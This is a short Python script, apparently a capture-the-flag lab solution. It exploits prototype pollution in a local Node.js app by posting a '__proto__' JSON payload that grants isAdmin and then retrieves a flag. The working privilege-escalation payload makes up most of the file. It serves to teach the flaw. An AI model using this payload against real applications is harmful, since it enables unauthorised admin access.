"""31 Prototype pollution (Node.js): a recursive merge copies "__proto__" keys into
Object.prototype, so every object suddenly 'has' isAdmin."""
import requests
from common import step, show, find_flag, done

NODE = "http://localhost:5005"
requests.post(f"{NODE}/api/reset")

step("Baseline: admin endpoint refuses")
show("/api/admin", requests.get(f"{NODE}/api/admin").text)
step("Normal profile update merges our JSON into the session object")
show("profile", requests.post(f"{NODE}/api/profile", data='{"name":"player"}').text)
step("Setting isAdmin directly is filtered")
show("isAdmin:true", requests.post(f"{NODE}/api/profile", data='{"isAdmin":true}').text)
step("Pollute the prototype instead. JSON.parse keeps '__proto__' as a normal key")
r = requests.post(f"{NODE}/api/profile", data='{"__proto__":{"isAdmin":true}}')
show("profile", r.text)
r = requests.get(f"{NODE}/api/admin")
show("/api/admin", r.text)
done(find_flag(r.text))
